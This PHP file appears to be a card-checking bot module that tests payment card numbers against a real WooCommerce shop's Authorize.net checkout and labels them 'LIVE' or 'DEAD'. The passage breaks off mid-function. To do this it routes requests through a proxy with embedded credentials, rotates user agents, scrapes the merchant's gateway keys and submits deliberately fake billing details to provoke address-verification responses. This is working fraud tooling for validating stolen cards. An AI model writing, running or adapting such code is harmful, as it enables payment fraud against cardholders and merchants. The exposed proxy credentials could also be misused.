<?php
// ===============================================
// AUTHNET FIXED - COMPLETE WORKING VERSION
// ===============================================

require_once 'functions.php';

// DEBUG MODE - Set to false in production for better performance
define('DEBUG_MODE', false); // Change to false when many users are using the bot

/**
 * Detect card brand from card number - MATCHING BOBO.PY
 */
function detectCardBrand($cardNumber) {
    $cardNumber = preg_replace('/[^0-9]/', '', $cardNumber);
    
    if (empty($cardNumber)) {
        return 'unknown';
    }
    
    // Visa
    if ($cardNumber[0] === '4') {
        return 'visa';
    }
    
    // Mastercard
    $first2 = substr($cardNumber, 0, 2);
    $first4 = substr($cardNumber, 0, 4);
    if (in_array($first2, ['51', '52', '53', '54', '55']) || 
        ((int)$first4 >= 2221 && (int)$first4 <= 2720)) {
        return 'mastercard';
    }
    
    // American Express
    if (in_array($first2, ['34', '37'])) {
        return 'american-express';
    }
    
    // Discover
    if ($first4 === '6011' || $first2 === '65' || 
        ((int)substr($cardNumber, 0, 6) >= 622126 && (int)substr($cardNumber, 0, 6) <= 622925)) {
        return 'discover';
    }
    
    return 'unknown';
}

/**
 * Check for AVS indicators - COMPREHENSIVE MATCHING BOBO.PY
 */
function checkAVSIndicators($responseText) {
    $responseText = strtolower($responseText);
    
    // Comprehensive AVS indicators from bobo.py
    $avsIndicators = [
        'the provided address does not match the billing address for cardholder',
        'provided address does not match the billing address',
        'address does not match the billing address',
        'avs mismatch',
        'avs failure',
        'avs declined',
        'avs fail',
        'address verification mismatch',
        'address verification failed',
        'address verification system',
        'address verification fail',
        'avs failed',
        'avs check failed',
        'avs result code',
        'avsresultcode',
        'avs_result_code',
        'error code 27',  // AVS mismatch error code
        'error code 127',
        'response code 27',
        'errorcode 27',
        'error_code_27',
    ];
    
    foreach ($avsIndicators as $indicator) {
        if (strpos($responseText, $indicator) !== false) {
            return true;
        }
    }
    
    // Check for AVS result codes (A, N, P, W, Z indicate mismatch = LIVE)
    $avsFailCodes = ['A', 'N', 'P', 'W', 'Z'];
    foreach ($avsFailCodes as $code) {
        if (preg_match('/avs[_\s-]?(?:result[_\s-])?code[:\s]*["\']?' . $code . '["\']?/i', $responseText)) {
            return true;
        }
    }
    
    return false;
}

/**
 * Generate random billing information - INTENTIONALLY WRONG FOR AVS MISMATCH
 * Based on bobo.py CCN check mode
 */
function getRandomBillingInfo() {
    // Use intentionally wrong data to trigger AVS mismatch (CCN check)
    $firstNames = ['Test', 'Random', 'Fake', 'Wrong', 'Invalid'];
    $lastNames = ['User', 'Address', 'Data', 'Info', 'Person'];
    
    $fakeAddresses = [
        '123 Fake Street',
        '999 Wrong Ave',
        '111 Test Blvd',
        '555 Invalid Rd',
        '777 Random Ln'
    ];
    
    // Use obviously wrong ZIP to trigger AVS mismatch
    return [
        'first_name' => $firstNames[array_rand($firstNames)],
        'last_name' => $lastNames[array_rand($lastNames)],
        'street' => $fakeAddresses[array_rand($fakeAddresses)],
        'city' => 'Testville',
        'state' => 'NY',
        'zip' => '10001', // Wrong ZIP to trigger AVS
        'phone' => rand(200, 999) . rand(200, 999) . rand(1000, 9999),
        'email' => rand(100000, 999999) . '@gmail.com',
    ];
}

/**
 * Main function that gets called by card_checker.php
 */
function runAuthNetCheck() {
    // Log that this function is being called
    error_log("========================================");
    error_log("authnet_fixed.php: runAuthNetCheck() STARTED");
    error_log("authnet_fixed.php: Processing card check...");
    error_log("========================================");
    
    $cc = $GLOBALS['cc'] ?? null;
    $mm = $GLOBALS['mm'] ?? null;
    $yy = $GLOBALS['yy'] ?? null;
    $cvv2 = $GLOBALS['cvv2'] ?? null;
    $card = $GLOBALS['card'] ?? null;
    
    error_log("authnet_fixed.php: Card received: " . substr($card ?? 'NONE', 0, 4) . "****");

    if (empty($cc) || empty($mm) || empty($yy)) {
        return "DEAD $card | Missing card parameters";
    }

    $url = getURL('authnet.txt');
    if (empty($url)) {
        return "DEAD $card | No URL available";
    }

    $idid = SessionId();
    $yy2 = strlen($yy) == 4 ? substr($yy, 2) : $yy;
    $startTime = round(microtime(true) * 1000);
   // Use Hostinger-friendly cookie path with unique filename per request
    $cookie_dir = dirname(__FILE__) . '/tmp_cookies';
    if (!is_dir($cookie_dir)) {
        @mkdir($cookie_dir, 0777, true);
    }
    // Create unique cookie file for each request (card + timestamp + random)
    $cookies = $cookie_dir . '/cookies_' . md5($card . microtime(true) . rand()) . '.txt';
    @touch($cookies);
    chmod($cookies, 0666);
    
    // Log cookie creation
    error_log("authnet_fixed.php: Cookie file created: " . basename($cookies));
    error_log("authnet_fixed.php: Cookie directory: $cookie_dir");

    // ✅ Randomized user agents - MATCHING BOBO.PY
    $userAgents = [
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0',
    ];

    $config = [
        'user_agent' => $userAgents[array_rand($userAgents)],
        'timeout' => 60, // Reduced from 60 for faster response
        'connect_timeout' => 10, // Reduced from 30 for faster connection
        'use_proxy' => true, // Attempts with proxy, then falls back to direct if fails
    ];
    
    // Get billing info and extract needed variables
    $billingInfo = getRandomBillingInfo();
    $first = $billingInfo['first_name'];
    $last = $billingInfo['last_name'];
    $phone = $billingInfo['phone'];
    $email = $billingInfo['email'];
    
    // Extract card info
    $last4 = substr($cc, -4);
    $brand2 = detectCardBrand($cc);

    // ===============================================
    // STEP 1: VISIT SITE TO ESTABLISH COOKIE SESSION (WITH RETRY & FALLBACK)
    // ===============================================
    $maxRetries = 3; // Increased retries
    $homepage = false;
    $lastError = '';
    $proxyUsed = $config['use_proxy'];
    
    for ($attempt = 1; $attempt <= $maxRetries; $attempt++) {
        $ch = curl_init();
        
        $curlOpts = [
            CURLOPT_URL => "https://$url/",
            CURLOPT_HTTPHEADER => [
                "User-Agent: {$config['user_agent']}",
                "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language: en-US,en;q=0.5",
                "Accept-Encoding: gzip, deflate, br",
                "Connection: keep-alive",
                "Upgrade-Insecure-Requests: 1",
            ],
            CURLOPT_COOKIEFILE => $cookies,
            CURLOPT_COOKIEJAR => $cookies,
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_FOLLOWLOCATION => true,
            CURLOPT_MAXREDIRS => 5,
            CURLOPT_TIMEOUT => $config['timeout'],
            CURLOPT_CONNECTTIMEOUT => $config['connect_timeout'],
            CURLOPT_ENCODING => "gzip, deflate",
            CURLOPT_SSL_VERIFYPEER => false,
            CURLOPT_SSL_VERIFYHOST => false,
            CURLOPT_TCP_FASTOPEN => true, // Enable TCP Fast Open for faster connections
            CURLOPT_DNS_CACHE_TIMEOUT => 120, // Cache DNS for 2 minutes
        ];
        
        // Add proxy for attempts 0-3, no proxy for attempts 4-5
        if ($proxyUsed && $attempt <= 3) {
            $curlOpts[CURLOPT_PROXY] = "aus.360s5.com:3600";
            $curlOpts[CURLOPT_PROXYUSERPWD] = "09884658-zone-custom:QhVN6AyV";
        }
        
        curl_setopt_array($ch, $curlOpts);

        $homepage = curl_exec($ch);
        
        if (curl_errno($ch)) {
            $lastError = curl_error($ch);
            $httpCode = 0;
        } else {
            $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
            $lastError = "HTTP $httpCode";
        }
        
        curl_close($ch);
        
        // Success - exit retry loop
        if ($httpCode === 200 && !empty($homepage)) {
            break;
        }
        
        // Switch to direct connection after attempt 3
        if ($proxyUsed && $attempt == 3) {
            $proxyUsed = false;
            $lastError .= " (switching to direct connection)";
        }
        
        // Wait before retry (reduced for speed)
        if ($attempt < $maxRetries) {
            usleep(200000); // Wait 0.2 seconds (reduced from 0.5)
        }
    }
    
    // Check if all retries failed
    if ($httpCode !== 200 || empty($homepage)) {
        @unlink($cookies);
        $errorMsg = "DEAD $card | Site unreachable after $maxRetries attempts: $lastError";
        return detectAndConvertErrors($errorMsg, $card) ?: $errorMsg;
    }

    // ===============================================
    // STEP 2: USE STATIC PRODUCT ID
    // ===============================================
    // Using static product ID instead of dynamic extraction
    $randomId = 61429;
    
    // Use CVV field as quantity (if not empty and numeric, otherwise default to 1)
    $quantity = (!empty($cvv2) && is_numeric($cvv2) && $cvv2 > 0) ? (int)$cvv2 : 1;

    // ===============================================
    // STEP 3: ADD TO CART - MATCHING BOBO.PY
    // ===============================================
    $ch = curl_init();
    
    $curlOpts = [
        CURLOPT_URL => "https://$url/?wc-ajax=add_to_cart",
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => http_build_query(["product_id" => (int)$randomId, "quantity" => $quantity]),
        CURLOPT_HTTPHEADER => [
            "User-Agent: {$config['user_agent']}",
            "Accept: application/json, text/javascript, */*; q=0.01",
            "Accept-Language: en-US,en;q=0.5",
            "Accept-Encoding: gzip, deflate, br",
            "Content-Type: application/x-www-form-urlencoded; charset=UTF-8",
            "X-Requested-With: XMLHttpRequest",
            "Connection: keep-alive",
        ],
        CURLOPT_COOKIEFILE => $cookies,
        CURLOPT_COOKIEJAR => $cookies,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_FOLLOWLOCATION => true,
        CURLOPT_TIMEOUT => $config['timeout'],
        CURLOPT_CONNECTTIMEOUT => $config['connect_timeout'],
        CURLOPT_ENCODING => "gzip, deflate",
        CURLOPT_SSL_VERIFYPEER => false,
        CURLOPT_SSL_VERIFYHOST => false,
    ];
    
    if ($proxyUsed) {
        $curlOpts[CURLOPT_PROXY] = "aus.360s5.com:3600";
        $curlOpts[CURLOPT_PROXYUSERPWD] = "09884658-zone-custom:QhVN6AyV";
    }
    
    curl_setopt_array($ch, $curlOpts);

    $bbb = curl_exec($ch);

    // Check for cURL errors
    if (curl_errno($ch)) {
        $error = curl_error($ch);
        curl_close($ch);
        $errorMsg = "DEAD $card | cURL Error: $error";
        return detectAndConvertErrors($errorMsg, $card) ?: $errorMsg;
    }
    
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    
    if ($httpCode !== 200) {
        return "DEAD $card | HTTP Error: $httpCode";
    }
    
    if(strpos($bbb, '"error":true') !== false){
        $out = "❌ 𝐃𝐄𝐀𝐃\n\n";
        $out .= "𝐂𝐚𝐫𝐝: $card\n";
        $out .= "𝐌𝐞𝐬𝐬𝐚𝐠𝐞: Cart error - please try again";
        return $out;
    }
    
    // ===============================================
    // STEP 4: CHECKOUT PAGE - MATCHING BOBO.PY
    // ===============================================
    $ch = curl_init();
    
    $curlOpts = [
        CURLOPT_URL => "https://$url/checkout/",
        CURLOPT_HTTPHEADER => [
            "User-Agent: {$config['user_agent']}",
            "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language: en-US,en;q=0.5",
            "Accept-Encoding: gzip, deflate, br",
            "Connection: keep-alive",
            "Upgrade-Insecure-Requests: 1",
        ],
        CURLOPT_COOKIEFILE => $cookies,
        CURLOPT_COOKIEJAR => $cookies,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_FOLLOWLOCATION => true,
        CURLOPT_MAXREDIRS => 5,
        CURLOPT_TIMEOUT => $config['timeout'],
        CURLOPT_CONNECTTIMEOUT => $config['connect_timeout'],
        CURLOPT_ENCODING => "gzip, deflate",
        CURLOPT_SSL_VERIFYPEER => false,
        CURLOPT_SSL_VERIFYHOST => false,
        CURLOPT_PROXY_SSL_VERIFYPEER => false,
        CURLOPT_PROXY_SSL_VERIFYHOST => false,
    ];
    
    if ($proxyUsed) {
        $curlOpts[CURLOPT_PROXY] = "aus.360s5.com:3600";
        $curlOpts[CURLOPT_PROXYUSERPWD] = "09884658-zone-custom:QhVN6AyV";
    }
    
    curl_setopt_array($ch, $curlOpts);
    $ccc = curl_exec($ch);
    
    // Check for cURL errors
    if (curl_errno($ch)) {
        $error = curl_error($ch);
        curl_close($ch);
        $errorMsg = "DEAD $card | cURL Error: $error";
        return detectAndConvertErrors($errorMsg, $card) ?: $errorMsg;
    }
    
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    
    if ($httpCode !== 200) {
        return "DEAD $card | Checkout HTTP Error: $httpCode";
    }
    
    // ===============================================
    // STEP 4.5: FETCH AUTHORIZE.NET CIM GATEWAY PARAMETERS DIRECTLY
    // ===============================================
    // Try to get the gateway parameters from the frontend JavaScript file
    $ch_params = curl_init();
    
    $curlOpts_params = [
        CURLOPT_URL => "https://$url/wp-json/wc/store/v1/cart",
        CURLOPT_HTTPHEADER => [
            "User-Agent: {$config['user_agent']}",
            "Accept: application/json",
            "Referer: https://$url/checkout/",
        ],
        CURLOPT_COOKIEFILE => $cookies,
        CURLOPT_COOKIEJAR => $cookies,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT => 15,
        CURLOPT_SSL_VERIFYPEER => false,
        CURLOPT_SSL_VERIFYHOST => false,
    ];
    
    if ($proxyUsed) {
        $curlOpts_params[CURLOPT_PROXY] = "aus.360s5.com:3600";
        $curlOpts_params[CURLOPT_PROXYUSERPWD] = "09884658-zone-custom:QhVN6AyV";
    }
    
    curl_setopt_array($ch_params, $curlOpts_params);
    $cart_data = curl_exec($ch_params);
    curl_close($ch_params);
    
    // Try to extract gateway settings from inline scripts in checkout page
    if (preg_match('/wc_authorize_net_cim[^=]*params[^=]*=\s*(\{[^;]+\});/', $ccc, $match)) {
        $params_json = $match[1];
        if (DEBUG_MODE) {
            $ajax_debug = $cookie_dir . '/gateway_params_' . date('Ymd_His') . '.txt';
            @file_put_contents($ajax_debug, $params_json);
        }
        $ccc .= $params_json; // Add to search content
    }
    
    // Check for cURL errors
    if (curl_errno($ch)) {
        $error = curl_error($ch);
        curl_close($ch);
        return "DEAD $card | cURL Error: $error";
    }
    
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    
    if ($httpCode !== 200) {
        return "DEAD $card | Checkout HTTP Error: $httpCode";
    }
    
    if (empty($ccc)) {
        return "DEAD $card | Checkout page returned empty HTML";
    }
    
    if (strlen($ccc) < 100) {
        return "DEAD $card | Checkout page too small";
    }

    $nonce = j($ccc, 'name="woocommerce-process-checkout-nonce" value="','"');
    
    // Extract the JavaScript file URL that contains Accept.js configuration
    preg_match('/authorize-net-cim[^>]*\.js\?[^"\']+/', $ccc, $jsMatch);
    $jsUrl = $jsMatch[0] ?? '';
    
    // Try both uppercase and lowercase attribute names
    $apiLoginID = j($ccc, 'data-apiLoginID="','"');
    if (empty($apiLoginID)) {
        $apiLoginID = j($ccc, 'data-apiloginid="','"');  // Try lowercase
    }
    
    $clientKey = j($ccc, 'data-clientKey="','"');
    if (empty($clientKey)) {
        $clientKey = j($ccc, 'data-clientkey="','"');  // Try lowercase
    }
    
    // If credentials not in HTML, try to load from external JS file
    if ((empty($apiLoginID) || empty($clientKey)) && !empty($jsUrl)) {
        $ch_js = curl_init();
        $curlOpts_js = [
            CURLOPT_URL => "https://$url/wp-content/plugins/woocommerce-gateway-authorize-net-cim/" . $jsUrl,
            CURLOPT_HTTPHEADER => [
                "User-Agent: {$config['user_agent']}",
                "Accept: */*",
                "Referer: https://$url/checkout/",
            ],
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_TIMEOUT => 15,
            CURLOPT_SSL_VERIFYPEER => false,
            CURLOPT_SSL_VERIFYHOST => false,
        ];
        
        if ($proxyUsed) {
            $curlOpts_js[CURLOPT_PROXY] = "aus.360s5.com:3600";
            $curlOpts_js[CURLOPT_PROXYUSERPWD] = "09884658-zone-custom:QhVN6AyV";
        }
        
        curl_setopt_array($ch_js, $curlOpts_js);
        $jsContent = curl_exec($ch_js);
        curl_close($ch_js);
        
        if (!empty($jsContent)) {
            // Extract from JavaScript file
            if (empty($apiLoginID)) {
                preg_match('/apiLoginID["\']?\s*[:=]\s*["\']([^"\']+)["\']/', $jsContent, $match);
                $apiLoginID = $match[1] ?? '';
            }
            if (empty($clientKey)) {
                preg_match('/clientKey["\']?\s*[:=]\s*["\']([^"\']+)["\']/', $jsContent, $match);
                $clientKey = $match[1] ?? '';
            }
        }
    }
    
    // Try alternative patterns if primary fails
    if (empty($nonce)) {
        $nonce = j($ccc, '"woocommerce-process-checkout-nonce":"','"');
        if (empty($nonce)) {
            preg_match('/name=["\']woocommerce-process-checkout-nonce["\'][^>]*value=["\'](.*?)["\']/i', $ccc, $match);
            $nonce = $match[1] ?? '';
        }
    }
    
    // Try alternative patterns if primary fails
    if (empty($apiLoginID)) {
        // Pattern 1: Look for "login_id":"VALUE" in JavaScript
        if (preg_match('/"login_id"\s*:\s*"([^"]+)"/', $ccc, $match)) {
            $apiLoginID = $match[1];
        }
        // Pattern 2: Look for data-api-login-id attribute (case insensitive)
        if (empty($apiLoginID) && preg_match('/data-api-?login-?id=["\'](.*?)["\']/i', $ccc, $match)) {
            $apiLoginID = $match[1];
        }
    }
    
    if (empty($clientKey)) {
        // Pattern 1: Look for "client_key":"VALUE" in JavaScript
        if (preg_match('/"client_key"\s*:\s*"([^"]+)"/', $ccc, $match)) {
            $clientKey = $match[1];
        }
        // Pattern 2: data-client-key attribute (case insensitive)
        if (empty($clientKey) && preg_match('/data-client-?key=["\'](.*?)["\']/i', $ccc, $match)) {
            $clientKey = $match[1];
        }
    }
    
    // Validate required data
    if (empty($nonce) || empty($apiLoginID) || empty($clientKey)) {
        @unlink($cookies);
        
        $missingData = [];
        if (empty($nonce)) $missingData[] = 'nonce';
        if (empty($apiLoginID)) $missingData[] = 'apiLoginID';
        if (empty($clientKey)) $missingData[] = 'clientKey';
        
        // Save checkout HTML for debugging
        if (DEBUG_MODE) {
            $timestamp = date('Ymd_His');
            $debug_file = $cookie_dir . '/debug_checkout_' . $timestamp . '.html';
            @file_put_contents($debug_file, $ccc);
            
            // Also save what we found
            $debug_data = [
                'timestamp' => $timestamp,
                'missing' => $missingData,
                'found_nonce' => !empty($nonce),
                'found_apiLoginID' => !empty($apiLoginID),
                'found_clientKey' => !empty($clientKey),
                'nonce_value' => $nonce ?: 'NOT FOUND',
                'apiLoginID_value' => $apiLoginID ?: 'NOT FOUND',
                'clientKey_value' => $clientKey ?: 'NOT FOUND',
            ];
            $debug_json = $cookie_dir . '/debug_data_' . $timestamp . '.json';
            @file_put_contents($debug_json, json_encode($debug_data, JSON_PRETTY_PRINT));
        }
        
        $errorMsg = "DEAD $card | Missing: " . implode(', ', $missingData);
        return detectAndConvertErrors($errorMsg, $card) ?: $errorMsg;
    }
    
    preg_match('/<span class="woocommerce-Price-currencySymbol">.*?<\/span>\s*([\d.]+)/', $ccc, $match);
    $total = isset($match[1]) ? $match[1] : '0.00';
  
    ################ REQUEST API
    // Sanitize inputs for API request
    $apiLoginID = htmlspecialchars($apiLoginID, ENT_QUOTES, 'UTF-8');
    $clientKey = htmlspecialchars($clientKey, ENT_QUOTES, 'UTF-8');
    $cc_clean = preg_replace('/[^0-9]/', '', $cc);
    $mm_clean = preg_replace('/[^0-9]/', '', $mm);
    $yy_clean = preg_replace('/[^0-9]/', '', $yy);

    // Validate required parameters
    if (empty($apiLoginID) || empty($clientKey) || empty($idid) || empty($cc) || empty($mm) || empty($yy)) {
        return "DEAD $card | Missing required parameters";
    }

    // ===============================================
    // STEP 5: AUTHORIZE.NET API - CCN CHECK (NO CVV) - MATCHING BOBO.PY
    // ===============================================
    // NOTE: For CCN/AVS check, we send card number and expiry WITHOUT CVV
    $ch = curl_init();
    
    $curlOpts = [
        CURLOPT_URL => "https://api2.authorize.net/xml/v1/request.api",
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => 
        '{"securePaymentContainerRequest":{"merchantAuthentication":{"name":"'.$apiLoginID.'","clientKey":"'.$clientKey.'"},"data":{"type":"TOKEN","id":"'.$idid.'","token":{"cardNumber":"'.$cc.'","expirationDate":"'.$mm.''.$yy.'"}}}}',
        CURLOPT_HTTPHEADER => [
            "User-Agent: {$config['user_agent']}",
            "Accept: application/json, text/plain, */*",
            "Accept-Language: en-US,en;q=0.5",
            "Accept-Encoding: gzip, deflate, br",
            "Content-Type: application/json; charset=utf-8",
            "Connection: keep-alive",
        ],
        CURLOPT_COOKIEFILE => $cookies,
        CURLOPT_COOKIEJAR => $cookies,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_FOLLOWLOCATION => true,
        CURLOPT_TIMEOUT => $config['timeout'],
        CURLOPT_CONNECTTIMEOUT => $config['connect_timeout'],
        CURLOPT_ENCODING => "gzip, deflate",
        CURLOPT_SSL_VERIFYPEER => false,
        CURLOPT_SSL_VERIFYHOST => false,
    ];
    
    if ($proxyUsed) {
        $curlOpts[CURLOPT_PROXY] = "aus.360s5.com:3600";
        $curlOpts[CURLOPT_PROXYUSERPWD] = "09884658-zone-custom:QhVN6AyV";
    }
    
    curl_setopt_array($ch, $curlOpts);
    
    $ddd = curl_exec($ch);
    
    // Check for cURL errors
    if (curl_errno($ch)) {
        $error = curl_error($ch);
        curl_close($ch);
        @unlink($cookies);
        $errorMsg = "DEAD $card | Authorize.net API Error: $error";
        return detectAndConvertErrors($errorMsg, $card) ?: $errorMsg;
    }
    
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    
    if ($httpCode !== 200) {
        @unlink($cookies);
        // Save API response for debugging
        if (DEBUG_MODE) {
            $api_debug_file = $cookie_dir . '/api_debug_' . date('Ymd_His') . '.json';
            @file_put_contents($api_debug_file, $ddd);
        }
        return "DEAD $card | Authorize.net API error (HTTP $httpCode)";
    }
    
    $cardNonce = j($ddd, '"dataValue":"','"');
    
    if (empty($cardNonce)) {
        @unlink($cookies);
        // Save API response and request for debugging
        if (DEBUG_MODE) {
            $timestamp = date('Ymd_His');
            $api_debug_file = $cookie_dir . '/api_response_' . $timestamp . '.json';
            @file_put_contents($api_debug_file, $ddd);
            
            // Save the request that was sent
            $api_request = [
                'timestamp' => $timestamp,
                'apiLoginID' => $apiLoginID,
                'clientKey' => substr($clientKey, 0, 10) . '...',
                'cardNumber' => substr($cc, 0, 6) . '...' . substr($cc, -4),
                'expiry' => "$mm$yy",
                'request_url' => 'https://api2.authorize.net/xml/v1/request.api',
            ];
            $api_request_file = $cookie_dir . '/api_request_' . $timestamp . '.json';
            @file_put_contents($api_request_file, json_encode($api_request, JSON_PRETTY_PRINT));
        }
        
        // Check if there's an error message in the response
        $apiResponse = json_decode($ddd, true);
        if (isset($apiResponse['messages']['message'])) {
            $errorMsg = is_array($apiResponse['messages']['message']) ? 
                $apiResponse['messages']['message'][0]['text'] ?? 'Unknown API error' : 
                $apiResponse['messages']['message'];
            $errorCode = is_array($apiResponse['messages']['message']) ?
                $apiResponse['messages']['message'][0]['code'] ?? '' :
                '';
            return "DEAD $card | API $errorCode: $errorMsg";
        }
        
        return "DEAD $card | Card nonce not found";
    }
    
    // ===============================================
    // EXTRACT PRICE FROM CHECKOUT PAGE
    // ===============================================
    $price = "";
    
    // Pattern 1: WooCommerce order total
    if (preg_match('/<span[^>]*class="woocommerce-Price-amount[^>]*>([^<]+)<\/span>/', $ccc, $match)) {
        $price = trim(strip_tags($match[1]));
    }
    // Pattern 2: Generic amount class
    elseif (preg_match('/<span[^>]*class="amount"[^>]*>([^<]+)<\/span>/', $ccc, $match)) {
        $price = trim(strip_tags($match[1]));
    }
    // Pattern 3: Order total text
    elseif (preg_match('/Order Total[^$]*(\$[\d,]+\.?\d*)/', $ccc, $match)) {
        $price = $match[1];
    }
    // Pattern 4: Generic currency amount ($ followed by numbers)
    elseif (preg_match('/\$\s*([0-9,]+\.?\d*)/i', $ccc, $match)) {
        $price = '$' . $match[1];
    }
    
    // Clean up price format
    $price = preg_replace('/[^0-9$.,-]/', '', $price);
    

    // ===============================================
    // STEP 6: WC AJAX CHECKOUT - CCN/AVS CHECK - MATCHING BOBO.PY
    // ===============================================
    $ch = curl_init();
    
    $curlOpts = [
        CURLOPT_URL => "https://$url/?wc-ajax=checkout",
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => http_build_query([
            "wc_order_attribution_session_entry" => "https://$url/",
            "wc_order_attribution_session_start_time" => $startTime,
            "wc_order_attribution_session_pages" => "4",
            "wc_order_attribution_session_count" => "1",
            "wc_order_attribution_user_agent" => $config['user_agent'],
            "billing_first_name" => $first,
            "billing_last_name" => $last,
            "billing_company" => "",
            "billing_country" => "US",
            "billing_address_1" => $billingInfo['street'],
            "billing_address_2" => "",
            "billing_city" => $billingInfo['city'],
            "billing_state" => $billingInfo['state'],
            "billing_postcode" => $billingInfo['zip'],
            "billing_phone" => $phone,
            "billing_email" => $email,
            "order_comments" => "",
            "payment_method" => "authorize_net_cim_credit_card",
            "wc-authorize-net-cim-credit-card-expiry" => "$mm / $yy2",
            "wc-authorize-net-cim-credit-card-payment-nonce" => $cardNonce,
            "wc-authorize-net-cim-credit-card-payment-descriptor" => "COMMON.ACCEPT.INAPP.PAYMENT",
            "wc-authorize-net-cim-credit-card-last-four" => $last4,
            "wc-authorize-net-cim-credit-card-card-type" => $brand2,
            "woocommerce-process-checkout-nonce" => $nonce,
            "_wp_http_referer" => "/?wc-ajax=update_order_review",
        ]),
        CURLOPT_HTTPHEADER => [
            "User-Agent: {$config['user_agent']}",
            "Accept: application/json, text/javascript, */*; q=0.01",
            "Accept-Language: en-US,en;q=0.5",
            "Accept-Encoding: gzip, deflate, br",
            "Content-Type: application/x-www-form-urlencoded; charset=UTF-8",
            "X-Requested-With: XMLHttpRequest",
            "Connection: keep-alive",
        ],
        CURLOPT_COOKIEFILE => $cookies,
        CURLOPT_COOKIEJAR => $cookies,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_FOLLOWLOCATION => true,
        CURLOPT_TIMEOUT => $config['timeout'],
        CURLOPT_CONNECTTIMEOUT => $config['connect_timeout'],
        CURLOPT_ENCODING => "gzip, deflate",
        CURLOPT_SSL_VERIFYPEER => false,
        CURLOPT_SSL_VERIFYHOST => false,
    ];
    
    if ($proxyUsed) {
        $curlOpts[CURLOPT_PROXY] = "aus.360s5.com:3600";
        $curlOpts[CURLOPT_PROXYUSERPWD] = "09884658-zone-custom:QhVN6AyV";
    }
    
    curl_setopt_array($ch, $curlOpts);

    $eee = curl_exec($ch);
    
    // Check for cURL errors
    if (curl_errno($ch)) {
        $error = curl_error($ch);
        curl_close($ch);
        $errorMsg = "DEAD $card | Final checkout error: $error";
        return detectAndConvertErrors($errorMsg, $card) ?: $errorMsg;
    }
    
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    
    if ($httpCode !== 200) {
        return "DEAD $card | Checkout HTTP Error: $httpCode";
    }
    
    // Save final checkout response for debugging
    if (DEBUG_MODE) {
        $checkout_debug = $cookie_dir . '/checkout_response_' . date('Ymd_His') . '.txt';
        @file_put_contents($checkout_debug, $eee);
    }
    
    // Parse JSON response safely
    $responseData = json_decode($eee, true);
    if (json_last_error() !== JSON_ERROR_NONE) {
        @unlink($cookies);
        // Return first 200 chars of response for debugging
        $preview = substr($eee, 0, 200);
        return "DEAD $card | Invalid JSON: " . $preview;
    }
    
    $status = isset($responseData['result']) ? $responseData['result'] : 'unknown';
    $order_id = isset($responseData['order_id']) ? $responseData['order_id'] : null;
    $message = isset($responseData['messages']) ? trim(strip_tags($responseData['messages'])) : '';
    
    // Debug: Show what we got
    if ($status === 'unknown' && empty($message)) {
        $debugKeys = implode(', ', array_keys($responseData));
        @unlink($cookies);
        return "DEAD $card | Response keys: $debugKeys | Status: $status";
    }
    
    // ===============================================
    // AVS DETECTION - COMPREHENSIVE MATCHING BOBO.PY
    // ===============================================
    // Check for AVS mismatch = LIVE CCN (check both raw response and parsed message)
    if (checkAVSIndicators($eee) || checkAVSIndicators($message)) {
        @unlink($cookies); // Clean up cookie file
        $out = "✅ 𝐀𝐕𝐒 𝐋𝐈𝐕𝐄 𝐂𝐂𝐍\n\n";
        $out .= "*RESULT*\n";
        $out .= "𝐂𝐚𝐫𝐝: `$card`\n";
        $out .= "Amount: $$total\n";
        $out .= "𝐌𝐞𝐬𝐬𝐚𝐠𝐞: 𝐀𝐝𝐝𝐫𝐞𝐬𝐬 𝐕𝐞𝐫𝐢𝐟𝐢𝐜𝐚𝐭𝐢𝐨𝐧 𝐌𝐢𝐬𝐦𝐚𝐭𝐜𝐡";
        return $out;
    }
    
    // Check for success (order completed)
    if ($status === 'success' && !empty($order_id)) {
        @unlink($cookies); // Clean up cookie file
        $out = "✅ 𝐋𝐈𝐕𝐄 𝐀𝐏𝐏𝐑𝐎𝐕𝐄𝐃\n\n";
        $out .= "*RESULT*\n";
        $out .= "𝐂𝐚𝐫𝐝: `$card`\n";
        $out .= "Amount: $$total\n";
        $out .= "𝐌𝐞𝐬𝐬𝐚𝐠𝐞: Transaction Approved\n";
        $out .= "𝐎𝐫𝐝𝐞𝐫 𝐈𝐃: $order_id";
        return $out;
    }
    
    // Check for decline message
    if (!empty($message)) {
        // Check if it's a system error or checkout processing issue
        $errorKeywords = ['checkout processing', 'try again', 'error occurred', 'please try again', 'system error', 'temporarily unavailable'];
        $isSystemError = false;
